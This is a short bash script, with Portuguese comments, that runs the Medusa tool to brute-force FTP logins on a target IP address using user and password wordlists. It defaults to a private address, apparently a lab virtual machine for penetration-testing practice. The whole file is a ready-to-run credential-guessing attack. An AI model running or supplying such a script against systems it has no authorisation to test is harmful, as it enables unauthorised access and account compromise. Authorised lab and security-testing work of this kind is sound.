#!/bin/bash
# Ataque de força bruta ao serviço FTP com Medusa
# Uso: ./ftp-bruteforce.sh <IP_DO_ALVO>

TARGET="${1:-192.168.56.102}"

medusa -h "$TARGET" \
  -U ../wordlists/users.txt \
  -P ../wordlists/passwords.txt \
  -M ftp \
  -t 6
